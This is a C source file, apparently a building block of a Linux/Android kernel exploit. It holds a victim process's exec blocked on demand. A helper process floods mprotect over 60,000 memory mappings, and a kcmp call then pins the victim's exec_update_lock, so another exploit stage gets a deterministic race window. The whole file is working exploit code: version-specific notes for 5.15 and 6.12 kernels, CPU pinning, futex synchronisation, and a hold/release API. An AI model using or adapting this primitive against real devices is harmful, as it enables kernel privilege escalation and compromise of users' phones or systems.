/* A176 5.15.197 deterministic exec window (ported from timer_a176_chain.c).
 *
 * A throwaway "parker" process spawns a CLONE_VM fleet that hammers
 * mprotect on a 60k-VMA range; the parker then execs and blocks inside
 * exec_mmap() while holding its own signal->exec_update_lock for writing.
 * A kcmp(victim, parker) holder read-locks the victim's exec_update_lock
 * first (kcmp orders by address, so the victim's signal_struct must be the
 * lower one) and then blocks on the parker's write lock, keeping the
 * victim's read lock held.  The victim's exec_mmap() down_write_killable()
 * then blocks until the holder is killed.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define HVMA_COUNT 60000
#define HELPER_STACK (1 << 20)
#define HPAGE 4096UL
#define HKTRIG_LOCKERS 3

static int g_park_n = 8;
static int g_park_ms = 60000;
static volatile int g_park_started, g_park_go;
static void *g_frag_base;
static size_t g_frag_len;
static pid_t g_holder = -1, g_parker = -1;
static int g_role_w = -1;
static int g_holder_blocked;
static char g_wait_wchan[96];   /* last wchan observed while waiting for parker */

static long hnow(void)
{
    struct timespec ts;

    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000L + ts.tv_nsec / 1000000L;
}

static void hpin(int cpu)
{
    cpu_set_t s;

    CPU_ZERO(&s);
    CPU_SET(cpu & 7, &s);
    sched_setaffinity(0, sizeof(s), &s);
}

static int hfutex_wait(volatile int *p, int v)
{
    return (int)syscall(SYS_futex, (int *)p, 0, v, NULL, NULL, 0);
}

static void hfutex_wake(volatile int *p)
{
    syscall(SYS_futex, (int *)p, 1, 0x7fffffff, NULL, NULL, 0);
}

static int prepare_frag(void)
{
    size_t len = (size_t)HVMA_COUNT * HPAGE;
    int fd = (int)syscall(SYS_memfd_create, "vma-page", 1);
    void *base;

    if (fd < 0 || ftruncate(fd, HPAGE))
        return -1;
    base = mmap(NULL, len, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (base == MAP_FAILED)
        return -1;
    for (unsigned long i = 0; i < HVMA_COUNT; i++) {
        void *want = (char *)base + i * HPAGE;

        if (mmap(want, HPAGE, PROT_READ, MAP_SHARED | MAP_FIXED, fd, 0) != want)
            return -1;
    }
    close(fd);
    g_frag_base = base;
    g_frag_len = len;
    return 0;
}

static int hspawn_vm(int (*fn)(void *), void *arg)
{
    void *st = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    int p;

    if (st == MAP_FAILED)
        return -1;
    p = clone(fn, (char *)st + HELPER_STACK, CLONE_VM | SIGCHLD, arg);
    if (p < 0)
        munmap(st, HELPER_STACK);
    return p;
}

static int hpark_locker_fn(void *x)
{
    int prot = PROT_NONE;
    long t0;

    /* Drop the parent's inherited descriptors (e.g. uhid fds). */
    for (int fd = 3; fd < 256; fd++)
        close(fd);
    hpin(1 + (int)((long)x % 7));
    __sync_fetch_and_add(&g_park_started, 1);
    while (!g_park_go)
        hfutex_wait(&g_park_go, 0);
    t0 = hnow();
    /* mprotect takes mmap_lock for WRITE.  begin_new_exec() on 6.12 does
     * down_write_killable(signal->exec_update_lock) and then
     * down_read_killable(old_mm->mmap_lock) while still holding it; a writer
     * here is what parks the exec.  mincore would take the READ lock and
     * actually let the exec's read lock through, so never add it. */
    while (hnow() - t0 < g_park_ms) {
        syscall(SYS_mprotect, g_frag_base, g_frag_len, prot);
        prot = prot == PROT_NONE ? PROT_READ : PROT_NONE;
    }
    _exit(0);
}

static void hself_reexec(char *const av[], char *const ep[])
{
    execve("/proc/self/exe", av, ep);
}

static void hmark(const char *m)
{
    int f;

    if (!getenv("HOLD_MARKS"))
        return;
    f = open("/data/local/tmp/rmgnext-cve99491-hold.marks",
             O_CREAT | O_WRONLY | O_APPEND | O_SYNC, 0644);

    if (f >= 0) {
        (void)!write(f, m, strlen(m));
        (void)!write(f, "\n", 1);
        close(f);
    }
}

static void hpark_main(void)
{
    char *const argv[] = { (char *)"", (char *)"xsleep", NULL };
    const char *henv = getenv("HOLDN");

    if (henv) {
        int hv = atoi(henv);

        if (hv > 0 && hv < 256)
            g_park_n = hv;
    }
    char *const envp[] = { NULL };
    char c;

    setpgid(0, 0);
    if (g_role_w >= 0) {
        /* The role pipe read end is a separate fd created by the parent. */
    }
    if (read(3, &c, 1) != 1 || c != 'Y')
        _exit(0);
    close(3);
    hpin(1);
    g_park_started = 0;
    if (prepare_frag())
        _exit(110);
    hmark("frag-ok");
    for (int i = 0; i < g_park_n; i++)
        if (hspawn_vm(hpark_locker_fn, (void *)(long)i) < 0)
            _exit(111);
    while (g_park_started < g_park_n)
        sched_yield();
    hmark("fleet-ok");
    g_park_go = 1;
    hfutex_wake(&g_park_go);
    usleep(50000);
    hmark("reexec");
    hself_reexec(argv, envp);
    _exit(112);
}

static int proc_state_char(pid_t p)
{
    char path[64], buf[512];
    char *rp;
    int fd, n;

    snprintf(path, sizeof path, "/proc/%d/stat", (int)p);
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return '?';
    n = read(fd, buf, sizeof buf - 1);
    close(fd);
    if (n <= 0)
        return '?';
    buf[n] = 0;
    rp = strrchr(buf, ')');
    if (!rp || rp[1] != ' ')
        return '?';
    return rp[2];
}

static int proc_wchan_has(pid_t p, const char *needle)
{
    char path[64], buf[128];
    int fd, n;

    snprintf(path, sizeof path, "/proc/%d/wchan", (int)p);
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return 0;
    n = read(fd, buf, sizeof buf - 1);
    close(fd);
    if (n <= 0)
        return 0;
    buf[n] = 0;
    return strstr(buf, needle) != NULL;
}

void proc_wchan_copy(pid_t p, char *out, size_t cap)
{
    char path[64];
    int fd, n;

    out[0] = 0;
    snprintf(path, sizeof path, "/proc/%d/wchan", (int)p);
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return;
    n = read(fd, out, cap - 1);
    close(fd);
    if (n > 0)
        out[n] = 0;
    else
        out[0] = 0;
}

/* 6.12 renamed exec_mmap to exec_mm_release and the parker blocks in
 * down_read_killable(mm->mmap_lock) inside begin_new_exec, so the old
 * needle set misses.  Accept any of the 6.12 blocking sites. */
static int exec_blocked_wchan(pid_t p)
{
    return proc_wchan_has(p, "exec_mmap") ||
           proc_wchan_has(p, "exec_mm_release") ||
           proc_wchan_has(p, "begin_new_exec") ||
           proc_wchan_has(p, "rwsem") ||
           proc_wchan_has(p, "down_read") ||
           proc_wchan_has(p, "down_write") ||
           proc_wchan_has(p, "mmap") ||
           proc_wchan_has(p, "execve");
}

static int wait_parker_parked(pid_t p, int ms)
{
    long t0 = hnow();
    char st = '?';

    g_wait_wchan[0] = 0;
    while (hnow() - t0 < ms) {
        if (p > 0) {
            st = proc_state_char(p);
            if (st == 'D') {
                proc_wchan_copy(p, g_wait_wchan, sizeof(g_wait_wchan));
                if (exec_blocked_wchan(p))
                    return 0;
            }
            if (st == 'Z' || st == 'X')
                break;
        }
        usleep(200);
    }
    return -1;
}

const char *hold_last_wchan(void)
{
    return g_wait_wchan;
}

static void kcmp_holder(int go_r, int ready_w, pid_t v, pid_t x)
{
    char c;
    long r;

    hpin(6);
    for (int fd = 3; fd < 256; fd++)
        if (fd != go_r && fd != ready_w)
            close(fd);
    if (write(ready_w, "r", 1) != 1)
        _exit(7);
    if (read(go_r, &c, 1) != 1)
        _exit(8);
    r = syscall(SYS_kcmp, v, x, 3 /*KCMP_VM*/, 0L, 0L);
    (void)r;
    _exit(0);
}

static int wait_holder_blocked(pid_t h, int ms)
{
    long t0 = hnow();

    while (hnow() - t0 < ms) {
        char st;

        if (h <= 0)
            return -1;
        st = proc_state_char(h);
        if (st == 'D') {
            if (exec_blocked_wchan(h) || proc_wchan_has(h, "kcmp"))
                return 0;
        }
        if (st == 'Z' || st == 'X' || st == '?')
            return -1;
        usleep(200);
    }
    return -1;
}

/* Public API --------------------------------------------------------- */

pid_t hold_fork_parker(void)
{
    int role[2];

    if (pipe(role))
        return -1;
    g_parker = fork();
    if (g_parker == 0) {
        close(role[1]);
        dup2(role[0], 3);
        if (role[0] != 3)
            close(role[0]);
        /* The parker execs only after exec_mmap, so O_CLOEXEC would not
         * drop the parent's uhid fds (and the clones inherit them)
         * until after the window is already open.  Close them now. */
        for (int fd = 4; fd < 256; fd++)
            close(fd);
        hpark_main();
        _exit(113);
    }
    close(role[0]);
    g_role_w = role[1];
    return g_parker;
}

void hold_go_parker(void)
{
    if (g_role_w >= 0) {
        (void)!write(g_role_w, "Y", 1);
        close(g_role_w);
        g_role_w = -1;
    }
}

int hold_wait_parked(pid_t p, int ms)
{
    return wait_parker_parked(p, ms);
}

/* Install the kcmp holder on victim v against parker p. */
int hold_install(pid_t v, pid_t p)
{
    for (int t = 0; t < 60; t++) {
        int hg[2], hp[2];
        pid_t h;
        char c = 0;

        if (pipe(hg) || pipe(hp))
            return -1;
        h = fork();
        if (h == 0) {
            close(hg[1]);
            close(hp[0]);
            kcmp_holder(hg[0], hp[1], v, p);
        }
        close(hg[0]);
        close(hp[1]);
        {
            fd_set rf;
            struct timeval tv = { 0, 500000 };

            FD_ZERO(&rf);
            FD_SET(hp[0], &rf);
            if (select(hp[0] + 1, &rf, NULL, NULL, &tv) > 0 &&
                read(hp[0], &c, 1) == 1) {
                if (write(hg[1], "g", 1) != 1) { }
                close(hg[1]);
                hg[1] = -1;
                if (wait_holder_blocked(h, 400) == 0) {
                    g_holder = h;
                    g_holder_blocked = 1;
                    close(hp[0]);
                    return 0;
                }
            }
        }
        if (hg[1] >= 0)
            close(hg[1]);
        close(hp[0]);
        if (h > 0)
            (void)!kill(h, SIGKILL);
        usleep(150000);
    }
    return -1;
}

void hold_release(void)
{
    if (g_holder > 0) {
        (void)!kill(g_holder, SIGKILL);
        for (int i = 0; i < 50; i++) {
            if (waitpid(g_holder, NULL, WNOHANG) == g_holder)
                break;
            usleep(1000);
        }
        waitpid(g_holder, NULL, WNOHANG);
        g_holder = -1;
    }
    g_holder_blocked = 0;
}

void hold_kill_parker(void)
{
    if (g_role_w >= 0) {
        close(g_role_w);
        g_role_w = -1;
    }
    if (g_parker > 0) {
        (void)!kill(-g_parker, SIGKILL);
        (void)!kill(g_parker, SIGKILL);
        waitpid(g_parker, NULL, WNOHANG);
        g_parker = -1;
    }
}

int hold_holder_blocked(void)
{
    return g_holder_blocked;
}
